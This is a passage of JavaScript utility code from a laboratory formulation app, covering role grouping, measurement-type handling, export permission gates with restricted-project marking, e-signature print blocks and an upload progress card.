const FL_TEAM_ROLE_GROUP = { team_lab_manager: flMsg('ui.util.role_lab_managers', null, "Lab managers"), team_formulator: flMsg('ui.util.role_formulators', null, "Formulators"), team_technician: flMsg('ui.util.role_technicians', null, "Technicians"),
  team_qa_reviewer: flMsg('ui.util.role_qa_reviewers', null, "QA reviewers"), team_viewer: flMsg('ui.util.role_viewers', null, "Viewers"), team_auditor: flMsg('ui.util.role_auditors', null, "Auditors"), team_it_admin: flMsg('ui.util.role_it_admins', null, "IT admins"), '': flMsg('ui.proj.no_role_yet', null, "No role yet") };
// People grouped by main role, for staffing (Jun, 19 Oct): the owner first (`isOwner`), then each role in
// FL_TEAM_ROLE_ORDER, then anyone without a known role; A–Z inside each group (flSortPeople).
// [{ key: 'owner' | role key | '', people }], empty groups left out. Extra roles don't move anyone.
function flGroupPeopleByRole(list, nameOf, roleOf, isOwner) {
  const n = FL_TEAM_ROLE_ORDER.length;
  const rank = p => { if (isOwner && isOwner(p)) return -1; const i = FL_TEAM_ROLE_ORDER.indexOf(roleOf(p) || ''); return i < 0 ? n : i; };
  const groups = new Map();
  flSortPeople(list, nameOf).forEach(p => { const r = rank(p); if (!groups.has(r)) groups.set(r, []); groups.get(r).push(p); });
  return [...groups.keys()].sort((a, b) => a - b).map(r => ({ key: r < 0 ? 'owner' : (FL_TEAM_ROLE_ORDER[r] || ''), people: groups.get(r) }));
}

// Declared order first (only the values actually present), then anything the
// data carries that the enum does not, alphabetically. Used by every filter
// group whose values are an enumeration.
function flEnumOrder(present, declared) {
  const have = (present || []).filter(v => v != null && v !== '');
  const dcl = declared || [];
  return [...dcl.filter(v => have.includes(v)), ...have.filter(v => !dcl.includes(v)).sort(flByLabel)];
}

// ============================================================
// RESULT ARMS — the one rule for "a parameter's value" on an entity ------------------
// Every reading counts; each run CONDITION is its own series ("arm" — 25 °C
// vs 40 °C storage); a point is one test DATE, the mean of every reading taken
// that day. An entity measured under two storage conditions has two arms, and
// the PRIMARY one — the longest record, then the most recent — is what a bare
// `pH` means in a query, what Find by Results filters on unless it is scoped to
// a condition, and what Compare Results shows on its first line.
//
// Same rule as the Test Performance rollup (_perfParamSummaries) and Compare's
// cells. This is the lean version, because search runs over every entity on
// every keystroke: grouping uses the raw condition values, not their resolved
// labels (_condSummary looks up the Test Method per reading).
//
// Until 2026-09-21 search pooled the arms: `pH_mean` averaged an ambient arm
// with an accelerated one, weighted by reading count, and `pH_n` counted
// READINGS (80 for a 27-report triplicate study) where Compare's n counts DATES.
//
// Returns Map<name, arm[]>, arms sorted primary-first:
//   { cond (raw key), m0 (a sample measurement for labels), unit,
//     n (dates), readings, latest, mean, min, max, points: [{ day, value, n }] }
function _resultCondKey(m) {
  const c = m && m.conditions;
  if (!c || typeof c !== 'object') return '';
  return Object.keys(c).filter(k => c[k] != null && c[k] !== '').sort().map(k => k + '=' + c[k]).join('; ');
}

// ---- One number per measurement (12v) ------------------------------------
// The ONE way a test measurement becomes a number. Every chart, rollup,
// analysis, smart-search field and the MCP mirror (mcp/tools/_meas.js) go
// through here — never parseFloat(m.value):
//   • a saved time series / distribution carries "12 points" / "8 bins" in
//     m.value, so parseFloat read the POINT COUNT as the result;
//   • an ordinal label parses by its digits ("6B" → 6, "2H" → 2), which turns
//     pencil hardness upside down and loses HB / F / H entirely.
//
//   scalar        its value
//   time_series   reduced — opts.ts: 'final' (default) | 'initial' | 'peak' | 'auc'
//   distribution  reduced — opts.dist: 'D50' (default) | 'D10' | 'D90' | 'peak-bin' | 'mean-bins';
//                 NaN when the distribution has no such bin (never a stand-in bin)
//   ordinal       NaN — unless opts.ordinal === 'rank': its 1-based position on
//                 its own scale ("6B" on the pencil scale → 1); NaN off-scale
//   categorical   NaN — text is never a number
// Returns { value, type, kind: 'value' | 'reduced' | 'rank' | 'none', red }.
const FL_MEAS_TYPES = ['scalar', 'ordinal', 'categorical', 'time_series', 'distribution'];
function flMeasType(m) {
  if (!m) return 'scalar';
  if (m.type && FL_MEAS_TYPES.indexOf(m.type) >= 0) return m.type;
  return m.valueType === 'Categorical' ? 'categorical' : 'scalar';
}
// One pill per measurement type (14b), the same colour wherever a type is
// shown: Test Methods table / cards / page, Test Panel and Test Report rows,
// Find by Results. Export reads a cell's text, so the pill exports as its
// label ("Ranked scale"), and print rebuilds from that text.
const FL_MEAS_TYPE_LABELS = { scalar: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.ec063111e8", { defaultValue: "Number" }) : ('Number')), time_series: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.180854e9c4", { defaultValue: "Curve" }) : ('Curve')), distribution: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.d0c0277b1d", { defaultValue: "Distribution" }) : ('Distribution')), ordinal: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.74c86287ec", { defaultValue: "Ranked scale" }) : ('Ranked scale')), categorical: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.42eb3b0642", { defaultValue: "Text" }) : ('Text')) };
function flMeasTypePill(type, opts) {
  const t = FL_MEAS_TYPE_LABELS[type] ? type : 'scalar';
  const o = opts || {};
  const label = o.label || FL_MEAS_TYPE_LABELS[t];
  return `<span class="mt-pill mt-${t}${o.cls ? ' ' + o.cls : ''}"${o.tip ? ` data-tip="${esc(o.tip)}"` : ''}>${esc(label)}</span>`;
}
// A grade in its scale's own spelling (14e): case and extra spaces don't
// matter — "hb" → "HB", "very  GOOD" → "Very good". null when it isn't a grade
// on the scale. Used wherever a grade is typed or pasted (spec boxes, bulk
// paste, the report's grade dropdown), so what's saved is the scale's word.
function flGradeOf(scale, v) {
  if (!Array.isArray(scale) || v == null) return null;
  const k = s => String(s).trim().replace(/\s+/g, ' ').toUpperCase();
  const want = k(v);
  if (!want) return null;
  const hit = scale.find(g => k(g) === want);
  return hit == null ? null : String(hit);
}
// Which measurement type? (14r) The type decides how a reading is judged,
// plotted, averaged and searched, and picking Text for an ordered scale quietly
// loses grading, trends and range search (production's pencil hardness, 13x).
// One line per type for the type dropdowns (method form, panel and report
// rows), and the full comparison for the method form and About Test Methods.
const FL_MEAS_TYPE_HINTS = {
  scalar: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.e72e9cac3d", { defaultValue: "One value per reading (pH 6.8, 3900 cP). Trends, control charts, averages, DOE models and range search." }) : ('One value per reading (pH 6.8, 3900 cP). Trends, control charts, averages, DOE models and range search.')),
  time_series: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.b7704d3f9b", { defaultValue: "Values over time or a sweep (drying, stress–strain). Judged and trended on its final point; the whole curve shows on the report." }) : ('Values over time or a sweep (drying, stress–strain). Judged and trended on its final point; the whole curve shows on the report.')),
  distribution: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.8cca96a37e", { defaultValue: "Bins, such as particle size. Judged and trended on the D-value its spec names (D50 if none)." }) : ('Bins, such as particle size. Judged and trended on the D-value its spec names (D50 if none).')),
  ordinal: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.ced7e36580", { defaultValue: "Grades in order, like HB or 4B, or your own (Poor → Excellent). Judged as \"this grade or better\"; trends as steps; searchable as a grade range." }) : ('Grades in order, like HB or 4B, or your own (Poor → Excellent). Judged as "this grade or better"; trends as steps; searchable as a grade range.')),
  categorical: (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.object.bfafb50c48", { defaultValue: "Words with no order (Clear, Cohesive). Pass/fail on an exact match; no trends or averages. If the words have an order, use Ranked scale." }) : ('Words with no order (Clear, Cohesive). Pass/fail on an exact match; no trends or averages. If the words have an order, use Ranked scale.')),
};
function flMeasTypeHint(type) { return FL_MEAS_TYPE_HINTS[type] || FL_MEAS_TYPE_HINTS.scalar; }
function flMeasTypeGuideHtml() {
  const rows = [
    ['scalar', flMsg('ui.util.guide_scalar_use', null, "One value per reading: pH, viscosity, gloss"), '<code>6.8</code>', '<code>6.5..7.5</code> · <code>&gt;=60</code>', flMsg('ui.util.guide_scalar_get', null, "Trends, control charts, averages, DOE models, range search")],
    ['time_series', flMsg('ui.util.guide_ts_use', null, "Values over time or a sweep: drying, stress–strain"), 'time, value pairs', '<code>&gt;=4</code> (on the final point)', flMsg('ui.util.guide_ts_get', null, "Judged and trended on its final point; the full curve on the report")],
    ['distribution', flMsg('ui.util.guide_dist_use', null, "Particle size, molecular weight"), 'bins', '<code>D90 &lt;=35</code>', flMsg('ui.util.guide_dist_get', null, "Judged and trended on the D-value the spec names (D50 by default)")],
    ['ordinal', flMsg('ui.util.guide_ord_use', null, "Ordered grades: pencil hardness, cross-cut, rust, blistering, or your own scale (Poor → Excellent)"), 'a grade from the list', '<code>&gt;= HB</code>', flMsg('ui.util.guide_ord_get', null, "Step trends, median grade, grade-range search, worst / latest grade")],
    ['categorical', flMsg('ui.util.guide_cat_use', null, "Words with no order: appearance, failure mode"), 'free text', '<code>=pass</code>', flMsg('ui.util.guide_cat_get', null, "Pass/fail on an exact match, most-frequent summary, is / is-not search. No trends or averages")],
  ];
  const th = 'text-align:left;padding:6px 8px;font-size:10.5px;font-weight:700;letter-spacing:.04em;text-transform:uppercase;color:var(--dk-muted, #64748b);border-bottom:1px solid var(--border)';
  const td = 'padding:7px 8px;vertical-align:top;border-bottom:1px solid var(--surface-raised);font-size:12px;line-height:1.45';
  return `<div class="mt-guide">
    <div style="overflow-x:auto"><table style="width:100%;border-collapse:collapse">
      <thead><tr><th style="${th}">${flMsg('ui.col.type', null, "Type")}</th><th style="${th}">${flMsg('ui.util.guide_use_for', null, "Use it for")}</th><th style="${th}">${flMsg('ui.util.guide_you_enter', null, "You enter")}</th><th style="${th}">${flMsg('ui.util.guide_spec_like', null, "Spec looks like")}</th><th style="${th}">${flMsg('ui.util.guide_you_get', null, "You get")}</th></tr></thead>
      <tbody>${rows.map(r => `<tr><td style="${td};white-space:nowrap">${flMeasTypePill(r[0])}</td><td style="${td}">${r[1]}</td><td style="${td};white-space:nowrap">${r[2]}</td><td style="${td};white-space:nowrap">${r[3]}</td><td style="${td}">${r[4]}</td></tr>`).join('')}</tbody>
    </table></div>
    <div style="font-size:12px;line-height:1.5;margin-top:10px;color:var(--text)"><strong>${flMsg('ui.util.guide_rules', null, "Rules of thumb")}</strong>
      <ul style="margin:4px 0 0 18px;padding:0">
        <li>${flMsg('ui.util.guide_rule_order', null, "If the words have a natural order (better / worse), use <strong>Ranked scale</strong>, not Text, even when the scale is your own. Text can't say which is better, so it can't trend or rank.")}</li>
        <li>${flMsg('ui.util.guide_rule_number', null, "If you only need one number from a curve (time to dry, say), a <strong>Number</strong> is simpler than a Curve.")}</li>
        <li>${flMsg('ui.util.guide_rule_before', null, "The type can be changed later, but readings already saved keep theirs, so pick it before the first report.")}</li>
      </ul></div>
  </div>`;
}
function flShowMeasTypeGuide() {
  if (typeof showModal === 'function') showModal((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.dialog.modal.b05722088f", { defaultValue: "Which measurement type?" }) : ('Which measurement type?')), flMeasTypeGuideHtml(), () => true, true, null, (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.dialog.modal.db913e2f23", { defaultValue: "Done" }) : ('Done')));
}
// What THIS member may take out of the current workspace (0114, build 15x):
// 'all' | 'limited' (chart / table images and single-record prints) | 'none'.
// Always 'all' for the owner, on Free, in Local mode, and when Pro hasn't said
// (no policy loaded, or migration 0114 not applied). The export gate reads it.
function flMemberExportLevel() {
  try {
    const p = typeof window !== 'undefined' && window.__pro && window.__pro.getMemberPolicy ? window.__pro.getMemberPolicy() : null;
    if (!p || p.owner || p.missing) return 'all';
    return ['all', 'limited', 'none'].indexOf(p.export) >= 0 ? p.export : 'all';
  } catch (_) { return 'all'; }
}
// The export gate (step 2 of "what members can take out", 0114). Every route by
// which data leaves as a file, a print, an image or a clipboard copy starts with
// flExportAllowed(kind, what) — test/export-gate.test.js keeps the list whole.
//   bulk    lists, tables, whole-workspace and bundle copies (CSV / Excel /
//           JSON / list prints / share as file / copy to another workspace)
//   report  project / recall / DOE / method reports (one entry, many records)
//   file    stored files (attachments, SDS, CoA PDFs)
//   single  one record's print: CoA, test report, batch record, bench sheet,
//           spec sheet, labels; and the stability pull calendar (.ics), 23 Nov
//   image   chart / table images
//   label   barcode labels for containers, lots and equipment, and the stability pull list print (23 Nov): bench
//           work, not data taken out, so every level keeps them, 'none' too (Jun, 16 Nov); a restricted project's
//           wall still applies
// 'limited' keeps single and image (Jun, 2026-10-05). Allowed exports are
// logged to the workspace trail, refused ones too, so the owner sees both.
const FL_EXPORT_ALLOWED = { all: ['bulk', 'report', 'file', 'single', 'image', 'label'], limited: ['single', 'image', 'label'], none: ['label'] };
let _flExportLast = { key: '', at: 0 };
let _flPendingMark = null;   // EX1: the mark the next print window carries (set by the gate, used by flPreparePrintWindow)
let _flPendingSign = null;   // ES1: the approved records the next print window lists in its Approvals block

// ---- EX1: restricted exports (Jun, 19-20 Oct: mark, log, and the owner chooses; EX1-1 Bulk export enforced;
// EX1-2 the AI assistant under the switch). docs/team/EXPORTS_EX1_DESIGN.md. A route that takes records out passes
// them (opts.records); the gate then refuses when the owner's switch says so, logs one row per restricted project
// (filed under the project, so the row sits behind its wall), and the route marks its file (flRestrictedMark*).
// The project of any record: a project itself, a formula / DOE design by projectId, a batch / sample / test through its formula.
function _flRecProject(rec) {
  if (!rec || typeof db === 'undefined' || !db) return null;
  if ((db.projects || []).indexOf(rec) >= 0) return rec;
  if (rec.projectId) return _flProjOf(rec.projectId);
  return typeof _projectOfRecord === 'function' ? _projectOfRecord(rec) : null;
}
// The restricted projects among records: [{ id, name }], one each.
function flExportScope(records) {
  const out = new Map();
  (records || []).forEach(r => { const p = _flRecProject(r); if (p && p.restricted === true && !out.has(p.id)) out.set(p.id, p); });
  return [...out.values()];
}
// Records by id, from any collection (list exports know their rows' ids).
function flRecordsByIds(ids) {
  if (typeof db === 'undefined' || !db || !ids || !ids.length) return [];
  const want = new Set(ids.map(String)), out = [];
  ['projects', 'formulations', 'batches', 'samples', 'testResults', 'doeDesigns', 'notebookEntries', 'formulaVersions'].forEach(k => {
    (db[k] || []).forEach(r => { if (r && want.has(String(r.id))) out.push(r); });
  });
  return out;
}
// The owner's switch (0165): 'managers' = only the owner and lab managers may take restricted projects' records out.
function flRestrictedExportLevel() {
  try {
    const p = typeof window !== 'undefined' && window.__pro && window.__pro.getMemberPolicy ? window.__pro.getMemberPolicy() : null;
    return p && p.restrictedExport === 'managers' ? 'managers' : 'all';
  } catch (_) { return 'all'; }
}
// May this person take these restricted projects out? (Pro / Free: no capability list, never restricted.)
function flRestrictedExportOk(projects) {
  return !(projects && projects.length) || flRestrictedExportLevel() !== 'managers' || flCanCrossWalls();
}
// EX1-2 (Jun, 20 Oct: under the owner's switch): what the AI assistant may send to the outside AI service. With the
// switch on, someone who isn't the owner or a lab manager sends a view without the restricted projects' records.
function flAiDb() {
  if (typeof db === 'undefined' || !db) return db;
  const restricted = (db.projects || []).filter(p => p && p.restricted === true);
  if (!restricted.length || flRestrictedExportOk(restricted)) return db;
  return typeof flDbWithoutRestricted === 'function' ? flDbWithoutRestricted(db, restricted.map(p => p.id)) : db;
}
function flAiLeavesOutRestricted() { return typeof db !== 'undefined' && !!db && flAiDb() !== db; }
// The mark a file carries: "Restricted · Nova hand cream (client B)" (or two names, or "… and N more"), '' when none.
function flRestrictedMarkText(records) {
  const ps = flExportScope(records);
  if (!ps.length) return '';
  const names = ps.map(p => p.name || p.uid || 'a project');
  return 'Restricted · ' + (names.length <= 2 ? names.join(', ') : names.slice(0, 2).join(', ') + ' and ' + (names.length - 2) + ' more');
}
// ES1 (0173, 21 CFR Part 11 §11.50): a signed record's printout shows each signature: the printed name, the email,
// the date and time with its time zone, and the meaning (and the reason for an override or a withdrawal). Inline
// styles: it goes into print windows with their own CSS.
const _FL_SIG_MEANING = { approved: flMsg('ui.rv.sign_approved', null, "Approved"), override: flMsg('ui.rv.sign_override', null, "Approved (owner override)"), withdrawn: flMsg('ui.rv.sign_withdrawn', null, "Approval withdrawn"), released: flMsg('ui.util.sig_released', null, "Released for transfer") };
function flSignatureBlockHtml(records) {
  // Every approved record printed: signed ones with the signer, the rest marked "not e-signed" (Jun, 21 Oct), so on
  // paper an approval made without a password (signatures switched off, or before ES1) never passes for a signed one.
  let signed = 0, unsigned = 0;
  const rows = (records || []).filter(r => r && r.review && r.review.state === 'approved').map(r => {
    const rv = r.review, sig = !!rv.sig;
    if (sig) signed++; else unsigned++;
    let when = ''; try { when = flFormatDate(rv.at, { year: 'numeric', month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit', timeZoneName: 'short' }); } catch (_) {}
    const meaning = sig ? (_FL_SIG_MEANING[rv.meaning] || flMsg('ui.rv.sign_approved', null, "Approved")) : (rv.override ? flMsg('ui.util.sig_override_unsigned', null, "Approved (owner override), not e-signed") : flMsg('ui.util.sig_unsigned', null, "Approved, not e-signed"));
    // An unsigned approval names the person too when the workspace knows them (29 Nov: it printed the email alone).
    let nm = ''; if (!sig) { try { nm = typeof flNameForAccount === 'function' ? flNameForAccount(rv.email) : ''; } catch (_) {} }
    const who = sig ? `<strong>${esc(rv.signer || '')}</strong> (${esc(rv.email || '')})` : (nm && nm !== rv.email ? `<strong>${esc(nm)}</strong> (${esc(rv.email || '')})` : esc(rv.email || ''));
    return `<tr><td style="padding:3px 8px 3px 0;white-space:nowrap">${esc(r.uid || '')}</td><td style="padding:3px 8px">${esc(meaning)}${rv.note && rv.override ? ': ' + esc(rv.note) : ''}</td>` +
      `<td style="padding:3px 8px">${who}</td><td style="padding:3px 0 3px 8px;white-space:nowrap">${esc(when)}</td></tr>`;
  });
  if (!rows.length) return '';
  const notes = [];
  if (signed) notes.push('Signed in TTLab with the signer\'s password; each signature is kept, unchangeable, with the record.');
  if (unsigned) notes.push('Not e-signed: approved in TTLab without the approver\'s password.');
  return `<div class="fl-sig-block" style="margin-top:18px;padding-top:8px;border-top:1px solid var(--dk-line, #cbd5e1);font:12px/1.4 system-ui,sans-serif;color:var(--dk-text, #0f172a);break-inside:avoid">` +
    `<div style="font-weight:700;margin-bottom:4px">${unsigned ? flMsg('ui.util.sig_approvals', null, "Approvals") : flMsg('ui.util.sig_esignatures', null, "Electronic signatures")}</div><table style="border-collapse:collapse">${rows.join('')}</table>` +
    `<div style="margin-top:4px;font-size:10.5px;color:var(--dk-muted, #64748b)">${notes.join(' ')}</div></div>`;
}
// ES1 (Team): the approval columns a list export gains, one row per record (null: no record of a review on the list, or
// not Team). Approval says e-signed or not, like the printed block; Approved by is the printed name (or the email of an
// unsigned approval); Approved at is the server's time in the exporter's zone.
const FL_APPROVAL_EXPORT_HEADERS = ['Approval', 'Approved by', 'Approved at'];
function flApprovalExportCells(rowIds) {
  if (typeof flReviewOn !== 'function' || !flReviewOn() || !rowIds || !rowIds.length) return null;
  const byId = new Map(flRecordsByIds(rowIds.filter(Boolean)).filter(r => (db.formulations || []).includes(r) || (db.testResults || []).includes(r)).map(r => [String(r.id), r]));
  if (![...byId.values()].some(r => r.review && r.review.state && r.review.state !== 'none')) return null;
  const when = at => { try { return at ? flFormatDate(at, { year: 'numeric', month: 'short', day: 'numeric', hour: '2-digit', minute: '2-digit', timeZoneName: 'short' }) : ''; } catch (_) { return String(at || ''); } };
  const cells = rowIds.map(id => {
    const r = id ? byId.get(String(id)) : null, rv = r && r.review;
    if (!rv || !rv.state || rv.state === 'none') return ['', '', ''];
    if (rv.state === 'sent') return ['Sent for review', '', ''];
    if (rv.state === 'returned') return ['Returned', '', ''];
    if (rv.state !== 'approved') return ['', '', ''];
    const base = rv.override ? 'Approved (owner override)' : 'Approved';
    return [base + (rv.sig ? ', e-signed' : ', not e-signed'), rv.sig ? (rv.signer || rv.email || '') : (rv.email || ''), when(rv.at)];
  });
  return { headers: FL_APPROVAL_EXPORT_HEADERS.slice(), cells };
}
// A print's band at the top of the page (inline styles: it goes into print windows with their own CSS).
function flRestrictedMarkHtml(records) {
  return flRestrictedBandHtml(flRestrictedMarkText(records));
}
// A print window has no theme tokens, so the fallbacks print; print-color-adjust keeps the fill on paper.
function flRestrictedBandHtml(text) {
  return text ? `<div class="fl-restricted-band" style="clear:both;margin:0 0 12px;padding:8px 12px;border:2px solid #b45309;border-left-width:8px;border-radius:4px;background:var(--dk-amber-bg2, #fef3c7);color:var(--dk-amber-fg, #78350f);font:700 14px/1.35 system-ui,sans-serif;letter-spacing:.03em;-webkit-print-color-adjust:exact;print-color-adjust:exact">${esc(text)}</div>` : '';
}
// A CSV's first lines: the mark, then a blank line, before the header.
function flRestrictedCsvPrefix(records) {
  const t = flRestrictedMarkText(records);
  return t ? '"' + t.replace(/"/g, '""') + '"\r\n\r\n' : '';
}

// A CSV writer behind a gated route takes the gate's mark as its first lines (EX1; dogfooding 26 Nov: the analysis and
// compare CSVs went out unmarked). '' when the export holds no restricted project.
function flTakeCsvMark() {
  const m = _flPendingMark && Date.now() - _flPendingMark.at < 10000 ? _flPendingMark : null;
  _flPendingMark = null;
  return m ? flRestrictedCsvPrefix(m.records) : '';
}
// A page printed as it is (window.print on Analyze, Compare Results, Stability, Test Analytics) takes the gate's mark as
// a band at the top of what prints (dogfooding 26 Nov: a manager's print of Nova's comparison carried none). Shown on
// paper only, and gone after the print dialog closes. root: the element that prints.
function flPagePrintBand(root) {
  const m = _flPendingMark && Date.now() - _flPendingMark.at < 10000 ? _flPendingMark : null;
  _flPendingMark = null;
  if (!m || !root || typeof document === 'undefined') return;
  const band = document.createElement('div');
  band.className = 'fl-page-print-band';
  band.innerHTML = flRestrictedMarkHtml(m.records);
  root.insertBefore(band, root.firstChild);
  let gone = false;
  const done = () => { if (gone) return; gone = true; band.remove(); window.removeEventListener('afterprint', done); };
  window.addEventListener('afterprint', done);
  setTimeout(done, 60000);
}
// Why these records' exports are walled for me (the owner's switch, a restricted project), before any click, or null.
// The page greys the button with it (dogfooding 25 Nov: Print stayed lit on a restricted project's formula and refused
// on click). The click still runs: flExportAllowed says the same and logs the blocked row for the owner.
function flExportWallWhy(ids) {
  if (flRestrictedExportLevel() !== 'managers' || flCanCrossWalls()) return null;
  const ps = flExportScope(flRecordsByIds(ids));
  // The words flExportAllowed's toast uses (kept there in full: tests run that function on its own).
  return ps.length ? 'Exports from ' + ps.map(p => p.name || 'a restricted project').join(', ') + ' are limited to the owner and lab managers in this workspace.' : null;
}
// Why this person can't export this kind at all, or null. It asks nothing of the records (restricted projects are judged
// per export) and logs nothing, so a page can grey its button and say why before anyone clicks.
function flExportRefusal(kind, what) {
  const level = flMemberExportLevel();
  if ((FL_EXPORT_ALLOWED[level] || FL_EXPORT_ALLOWED.all).indexOf(kind) < 0) {
    return level === 'none'
      ? 'The workspace owner has turned off exports for members of this workspace.'
      : 'In this workspace, members can export images and single-record prints only (not ' + what + '). The workspace owner can change this.';
  }
  const caps = typeof window !== 'undefined' ? window.flMyCaps : null;
  if (kind === 'bulk' && Array.isArray(caps) && caps.indexOf('data.export') < 0) {
    return 'Your role exports single records only (a record\u2019s PDF, a label). Lists and the whole workspace need the Bulk export ability: formulators, QA reviewers, lab managers and the owner have it.';
  }
  return null;
}

// A new record says so (17 Nov: the five main forms closed without a word). One short line with its ID.
function flCreatedToast(rec) {
  try { if (rec && typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.a55200c125", { defaultValue: "{{p0}} created.", p0: rec.uid || rec.name || (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.4368cde530", { defaultValue: "Record" }) : ('Record')) }) : (`${rec.uid || rec.name || 'Record'} created.`)), 'success'); } catch (_) {}
}
// The server renumbered a record just made (a teammate had taken its ID): its "… created." note, if still on screen, is
// corrected in place, so it never names the old ID (17 Nov: "FORM-0035 created", then "Renumbered FORM-0035 → FORM-0037").
// True when it found one, so the caller needn't add a second note.
function flCreatedToastRenumber(oldUid, newUid) {
  try {
    const hit = [...document.querySelectorAll('#toast-stack .toast-msg')].find(m => m.textContent === `${oldUid} created.`);
    if (!hit) return false;
    hit.textContent = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.381c858172", { defaultValue: "{{p0}} created ({{p1}} was just taken by a teammate).", p0: newUid, p1: oldUid }) : (`${newUid} created (${oldUid} was just taken by a teammate).`));
    return true;
  } catch (_) { return false; }
}
// The export check's options for a stored file (Jun, 23 Nov: "should document export record more details", then "yes
// both"). rec: the record the file belongs to; type: its trail name ('ingredient', 'testResult', 'note' …); file: its
// name; kindLabel: what kind of document (optional); download: saved rather than opened. The record goes to the check, so
// a restricted project's wall applies to its files as it does to its prints; it used to be skipped for every file.
function flFileExportOpts(rec, type, file, kindLabel, download) {
  const who = rec ? [rec.uid, rec.name || rec.reportName || rec.title].filter(Boolean).join(' ') : '';
  const what = `${file || (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.87ac3d7645", { defaultValue: "a file" }) : ('a file'))}${kindLabel ? ' (' + kindLabel + ')' : ''}${who ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.a8aceddc99", { defaultValue: "from {{p0}}", p0: who }) : (' from ' + who)) : ''}`;
  return { records: rec ? [rec] : [], entity: rec && rec.id ? { type, id: rec.id } : null, noBand: true,
    detail: (download ? 'Downloaded ' : 'Opened ') + what };
}
// A spec as it reads on paper: "≥ 0.95", "≤ 10", "8–9.5", "= Pass" (OOS drill, 29 Nov: the report page showed what was
// typed, ">=0.95" and "8..9.5"). Display only; the spec field keeps its own syntax.
function flSpecDisplay(raw) {
  const t = String(raw == null ? '' : raw).trim();
  if (!t) return '';
  return t.replace(/^>=\s*/, '≥ ').replace(/^<=\s*/, '≤ ').replace(/^>\s*(?=\d|-)/, '> ').replace(/^<\s*(?=\d|-)/, '< ')
    .replace(/^=\s*(?=\S)/, '= ')
    .replace(/^(-?\d[\d.,]*)\s*(?:\.\.|\s-\s|–)\s*(-?\d[\d.,]*)$/, '$1–$2');
}
// One record taken out with no entity named (a batch record's print): file the row under it, so the trail names the
// batch and it shows in the batch's History (dogfood 5 Dec: "Exported workspace · Exported a batch record").
const _FL_EXPORT_KINDS = [['batches', 'batch'], ['formulations', 'formulation'], ['ingredients', 'ingredient'], ['samples', 'sample'],
  ['testResults', 'testResult'], ['equipment', 'equipment'], ['projects', 'project'], ['lots', 'lot']];
function _flExportEntityOf(r) {
  if (!r || !r.id || typeof db === 'undefined' || !db) return null;
  for (const [k, type] of _FL_EXPORT_KINDS) if (Array.isArray(db[k]) && db[k].some(x => x && x.id === r.id)) return { type, id: r.id };
  return null;
}
// Opening a file in the app's viewer is looking, not taking it out (Dan, 12 Dec), like a report's on-screen preview
// (RP1): no export level applies and nothing is logged. Download and Print still ask the full gate. `look` = this call
// only opens it, and the viewer is here to show it in.
// A file's type icon (icns-svg/filetypes, the Documents page's set), for a file listed on a record (Dan, 12 Dec).
function flFileIconHtml(name, mime) {
  const ic = typeof _docFileIcon === 'function' ? _docFileIcon({ name: name || '', mime: mime || '' }) : 'other';
  return `<img class="fl-ft-ic" src="icns-svg/filetypes/${ic}.svg" alt="" aria-hidden="true">`;
}
// ---- "Uploading…" (Dan, 13 Dec) ---------------------------------------------------------------------------------
// One small card while files upload: the animated TTLab mark, "Uploading <name>…" (or "Uploading 3 files…"), a
// progress bar, Stop and X. It shows only if an upload takes longer than a moment and closes when the last one finishes.
// X, or 30 s, folds it into a tab on the right edge (Dan, 14 Dec); the tab opens it again. Stop ends every upload in
// it: each file stays on this device, and TTLab tries again the next time it opens (the boot backfill).
// flUploadStart(name, size) → done(); done.progress(sentBytes) moves the bar; done.state(word); done.onStop = fn.
const _flUp = { list: [], timer: 0, giveUp: 0, card: null, tab: false };
function flUploadStart(name, size) {
  const e = { name: name || 'file', size: Math.max(1, +size || 1), sent: 0, fin: null };
  _flUp.list.push(e);
  // A new file opens the card again, even folded or after an earlier one gave up (14 Dec: on iPad one stuck upload
  // hid the card for every later upload in the tab).
  _flUp.tab = false;
  if (_flUp.list.length === 1 && !_flUp.card) { clearTimeout(_flUp.timer); _flUp.timer = setTimeout(_flUpShow, 300); }
  else _flUpShow();
  let done = false;
  const fin = function () {
    if (done) return; done = true; e.sent = e.size;
    const i = _flUp.list.indexOf(e); if (i >= 0) _flUp.list.splice(i, 1);
    if (!_flUp.list.length) _flUpHide(); else _flUpShow(true);
  };
  e.fin = fin;
  fin.progress = function (sent) { if (done) return; e.state = ''; e.sent = Math.min(e.size, Math.max(e.sent, +sent || 0)); _flUpShow(true); };
  fin.state = function (word) { if (done) return; e.state = word || ''; _flUpShow(true); };
  return fin;
}
function _flUpFold() { _flUp.tab = true; clearTimeout(_flUp.giveUp); _flUpShow(true); }
function _flUpOpen() { _flUp.tab = false; _flUpArm(); _flUpShow(true); }
function _flUpArm() { clearTimeout(_flUp.giveUp); _flUp.giveUp = setTimeout(() => { if (_flUp.list.length && _flUp.card) _flUpFold(); }, 30000); }
function _flUpStop() {
  const L = _flUp.list.slice(), n = L.length;
